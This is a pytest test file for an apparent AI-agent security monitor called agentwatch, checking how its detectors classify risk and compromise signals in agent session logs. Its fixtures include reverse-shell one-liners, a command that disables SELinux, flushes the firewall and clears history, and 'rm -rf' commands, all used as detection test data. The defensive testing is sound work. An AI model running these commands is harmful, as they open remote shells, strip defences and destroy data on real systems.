"""Destructive/access findings alone cap at "at risk" (Sprint 50, board).

Risk-class signals (SECURITY_RISK_ONLY_SIGNALS: rm -rf, sudo, chmod,
credential file reads, ...) can make a session at risk, never compromised,
unless the session also has a compromise-class finding (any other signal,
including unknown ones) at MEDIUM or above. Finding severities are never
changed: only the verdict aggregation in calculate_security_score().
"""

from __future__ import annotations

import inspect
import json
import re
from pathlib import Path

import pytest
from click.testing import CliRunner

from agentwatch.cli import _security_exit_code, cli
from agentwatch.detectors.base import Category, Severity, Warning
from agentwatch.detectors.security import credentials, network, privilege, supply_chain
from agentwatch.health.score import (
    SECURITY_RISK_ONLY_SIGNALS,
    calculate_security_score,
    is_compromise_escalated,
)
from agentwatch.themes import SECURITY_AT_RISK_FLOOR, security_tier_from_score

FIXTURES = Path(__file__).parent / "fixtures"


def _w(signal: str, severity: Severity, category: Category = Category.PRIVILEGE) -> Warning:
    return Warning(category=category, severity=severity, signal=signal, message=signal)


def _verdict(warnings: list[Warning]) -> tuple[int, str, int]:
    score = calculate_security_score(warnings)
    return score, security_tier_from_score(score), _security_exit_code(score)


class TestClassification:
    def test_risk_set_is_the_board_list(self):
        assert SECURITY_RISK_ONLY_SIGNALS == frozenset({
            "privilege_escalation", "dangerous_command", "mass_delete", "mass_overwrite",
            "sensitive_directory", "credential_access", "suspicious_host",
            "suspicious_port", "data_upload", "undeclared_egress", "skill_network",
            "new_skill", "skill_chain", "skill_install",
            # Download-and-run outside skills: risk class (board, gap 2 of
            # the 2026-12-17 sweep).
            "remote_script",
            # The agent changing agentwatch's own controls (round-2 red team).
            "monitor_tamper",
        })

    @pytest.mark.parametrize(("cls", "classes"), [
        # Every privilege detector, and every other detector with a risk signal.
        (privilege.PrivilegeEscalationDetector, {"privilege_escalation": "risk"}),
        (privilege.DangerousCommandDetector,
         {"dangerous_command": "risk", "takeover_command": "compromise"}),
        (privilege.MassFileOperationDetector, {"mass_delete": "risk", "mass_overwrite": "risk"}),
        (privilege.SensitiveDirectoryAccessDetector, {"sensitive_directory": "risk"}),
        (credentials.CredentialAccessDetector, {"credential_access": "risk"}),
        (credentials.CommandCredentialAccessDetector, {"credential_access": "risk"}),
        (credentials.CredentialExfiltrationDetector, {"credential_exfil": "compromise"}),
        (network.NetworkAnomalyDetector,
         {"suspicious_host": "risk", "suspicious_port": "risk", "data_upload": "risk"}),
        (network.UndeclaredEgressDetector, {"undeclared_egress": "risk"}),
        (supply_chain.SkillNetworkActivityDetector, {"skill_network": "risk"}),
        (supply_chain.NewSkillExecutionDetector, {"new_skill": "risk"}),
        (supply_chain.SkillChainDetector, {"skill_chain": "risk"}),
        (supply_chain.SkillInstallDetector, {"skill_install": "risk"}),
        (supply_chain.RemoteScriptDetector, {"remote_script": "risk"}),
        (privilege.MonitorTamperDetector, {"monitor_tamper": "risk"}),
    ])
    def test_every_signal_is_classified_on_purpose(self, cls, classes):
        """A detector that starts emitting a new signal must be classified
        here on purpose (unlisted would silently be compromise class)."""
        signals = set(re.findall(r'signal="([a-z_]+)"', inspect.getsource(cls)))
        assert signals == set(classes), signals ^ set(classes)
        for signal, cls_name in classes.items():
            assert (signal in SECURITY_RISK_ONLY_SIGNALS) == (cls_name == "risk"), signal

    def test_privilege_module_signals_are_all_covered(self):
        """Every signal literal in privilege.py belongs to a test row above."""
        found = set(re.findall(r'signal="([a-z_]+)"', inspect.getsource(privilege)))
        assert found == {"privilege_escalation", "dangerous_command", "takeover_command",
                         "mass_delete", "mass_overwrite", "sensitive_directory",
                         "monitor_tamper"}

    @pytest.mark.parametrize("signal", [
        "prompt_injection", "hidden_instruction", "indirect_injection",
        "secret_in_output", "secret_in_command", "secret_leak", "credential_exfil",
        "exfil_pattern", "large_outgoing", "c2_beacon", "repeated_beacon", "dns_exfil",
        "malicious_skill", "skill_credential_access", "takeover_command",
        "some_future_signal",
    ])
    def test_compromise_class_signals_are_not_listed(self, signal):
        assert signal not in SECURITY_RISK_ONLY_SIGNALS

    def test_low_compromise_does_not_escalate(self):
        assert not is_compromise_escalated([_w("secret_leak", Severity.LOW, Category.CREDENTIAL)])
        assert is_compromise_escalated([_w("secret_leak", Severity.MEDIUM, Category.CREDENTIAL)])

    def test_health_warnings_never_escalate(self):
        assert not is_compromise_escalated([_w("loop", Severity.CRITICAL, Category.PROGRESS)])


class TestVerdict:
    @pytest.mark.parametrize("signal", sorted(SECURITY_RISK_ONLY_SIGNALS))
    def test_risk_critical_alone_is_at_risk(self, signal):
        assert _verdict([_w(signal, Severity.CRITICAL)]) == (SECURITY_AT_RISK_FLOOR, "at_risk", 1)

    def test_many_risk_criticals_and_highs_stay_at_risk(self):
        warnings = [_w("dangerous_command", Severity.CRITICAL),
                    _w("privilege_escalation", Severity.CRITICAL),
                    _w("mass_delete", Severity.HIGH),
                    _w("data_upload", Severity.MEDIUM, Category.NETWORK)]
        assert _verdict(warnings) == (SECURITY_AT_RISK_FLOOR, "at_risk", 1)

    def test_risk_high_alone_deducts_normally(self):
        assert _verdict([_w("credential_access", Severity.HIGH)]) == (70, "at_risk", 1)

    def test_risk_critical_plus_compromise_medium_is_zero(self):
        warnings = [_w("dangerous_command", Severity.CRITICAL),
                    _w("secret_leak", Severity.MEDIUM, Category.CREDENTIAL)]
        assert _verdict(warnings) == (0, "compromised", 2)

    def test_compromise_critical_alone_is_zero(self):
        warnings = [_w("credential_exfil", Severity.CRITICAL, Category.CREDENTIAL)]
        assert _verdict(warnings) == (0, "compromised", 2)

    def test_compromise_low_plus_risk_critical_is_at_risk(self):
        warnings = [_w("secret_leak", Severity.LOW, Category.CREDENTIAL),
                    _w("dangerous_command", Severity.CRITICAL)]
        assert _verdict(warnings) == (SECURITY_AT_RISK_FLOOR, "at_risk", 1)

    def test_unknown_signal_critical_is_zero(self):
        warnings = [_w("brand_new_signal", Severity.CRITICAL, Category.NETWORK)]
        assert _verdict(warnings) == (0, "compromised", 2)

    def test_compromise_high_plus_risk_high_can_compromise(self):
        warnings = [_w("exfil_pattern", Severity.HIGH, Category.EXFILTRATION),
                    _w("mass_delete", Severity.HIGH)]
        assert _verdict(warnings) == (40, "compromised", 2)


class TestCliKeepsFullSeverity:
    """The verdict is capped; the findings themselves are not."""

    def test_security_scan_json_destructive_critical(self):
        res = CliRunner().invoke(cli, ["security-scan", "--json", "--log",
                                       str(FIXTURES / "check_security_critical.jsonl")])
        data = json.loads(res.output)
        assert res.exit_code == 1, res.output
        assert data["status"] == "at_risk"
        assert data["security_score"] == SECURITY_AT_RISK_FLOOR
        assert {(w["signal"], w["severity"]) for w in data["warnings"]} == {
            ("privilege_escalation", "critical"), ("dangerous_command", "critical"),
        }

    def test_check_security_json_destructive_critical(self):
        res = CliRunner().invoke(cli, ["check", "--security", "--json", "--log",
                                       str(FIXTURES / "check_security_critical.jsonl")])
        data = json.loads(res.output)
        assert res.exit_code == 1, res.output
        severities = {w["signal"]: w["severity"] for w in data["warnings"]
                      if w["signal"] in ("privilege_escalation", "dangerous_command")}
        assert severities == {"privilege_escalation": "critical",
                              "dangerous_command": "critical"}

    def test_security_scan_json_compromise_critical(self):
        res = CliRunner().invoke(cli, ["security-scan", "--json", "--log",
                                       str(FIXTURES / "check_security_compromised.jsonl")])
        data = json.loads(res.output)
        assert res.exit_code == 2, res.output
        assert data["status"] == "compromised"
        assert ("credential_exfil", "critical") in {
            (w["signal"], w["severity"]) for w in data["warnings"]
        }


def _bash_log(path: Path, commands: list[str]) -> Path:
    lines = []
    for i, cmd in enumerate(commands):
        use = {"type": "tool_use", "id": f"toolu_{i}", "name": "Bash", "input": {"command": cmd}}
        res = {"type": "tool_result", "tool_use_id": f"toolu_{i}", "content": "ok",
               "is_error": False}
        common = {"cwd": "/tmp/p", "sessionId": "s"}
        lines.append({"type": "assistant", "timestamp": f"2026-10-26T10:00:{2 * i:02d}Z",
                      "message": {"id": f"m{i}", "model": "claude-sonnet-4-5-20250929",
                                  "content": [use]}, **common})
        lines.append({"type": "user", "timestamp": f"2026-10-26T10:00:{2 * i + 1:02d}Z",
                      "message": {"role": "user", "content": [res]}, **common})
    path.write_text("".join(json.dumps(x) + "\n" for x in lines), encoding="utf-8")
    return path


def _scan(log: Path) -> tuple[int, dict]:
    res = CliRunner().invoke(cli, ["security-scan", "--json", "--log", str(log)])
    return res.exit_code, json.loads(res.output)


TAKEOVER_COMMANDS = [
    "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
    "nc -e /bin/sh h 4444",
    "python -c 'import socket;s=socket.socket();s.connect((\"h\",1))'",
    "setenforce 0 && iptables -F && history -c",
]


class TestTakeoverCommands:
    """Remote shells, listeners, log wiping and disabling security are not
    capped: on their own they make a session compromised."""

    @pytest.mark.parametrize("command", TAKEOVER_COMMANDS)
    def test_takeover_is_compromised(self, tmp_path, command):
        code, data = _scan(_bash_log(tmp_path / "s.jsonl", [command]))
        assert code == 2, data
        assert data["status"] == "compromised"
        assert ("takeover_command", "critical") in {
            (w["signal"], w["severity"]) for w in data["warnings"]
        }
        assert "dangerous_command" not in {w["signal"] for w in data["warnings"]}

    @pytest.mark.parametrize("commands", [["rm -rf /tmp/x"], ["sudo rm -rf /tmp"]])
    def test_destructive_alone_is_at_risk(self, tmp_path, commands):
        code, data = _scan(_bash_log(tmp_path / "s.jsonl", commands))
        assert code == 1, data
        assert data["status"] == "at_risk"
        assert "takeover_command" not in {w["signal"] for w in data["warnings"]}
        assert ("dangerous_command", "critical") in {
            (w["signal"], w["severity"]) for w in data["warnings"]
        }

    def test_earlier_rm_rf_does_not_hide_a_reverse_shell(self, tmp_path):
        """Both are reported: the first destructive command in the window must
        not mask a takeover command after it."""
        code, data = _scan(_bash_log(tmp_path / "s.jsonl", [
            "rm -rf /tmp/build", "ls", "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
        ]))
        assert code == 2, data
        signals = {w["signal"] for w in data["warnings"]}
        assert {"dangerous_command", "takeover_command"} <= signals

    def test_detection_set_is_unchanged(self):
        """Same regexes as before the split, in the same order."""
        d = privilege.DangerousCommandDetector
        assert d.DANGEROUS_PATTERNS == d.DESTRUCTIVE_COMMAND_PATTERNS + d.TAKEOVER_PATTERNS
        assert len(d.DANGEROUS_PATTERNS) == len(set(d.DANGEROUS_PATTERNS))
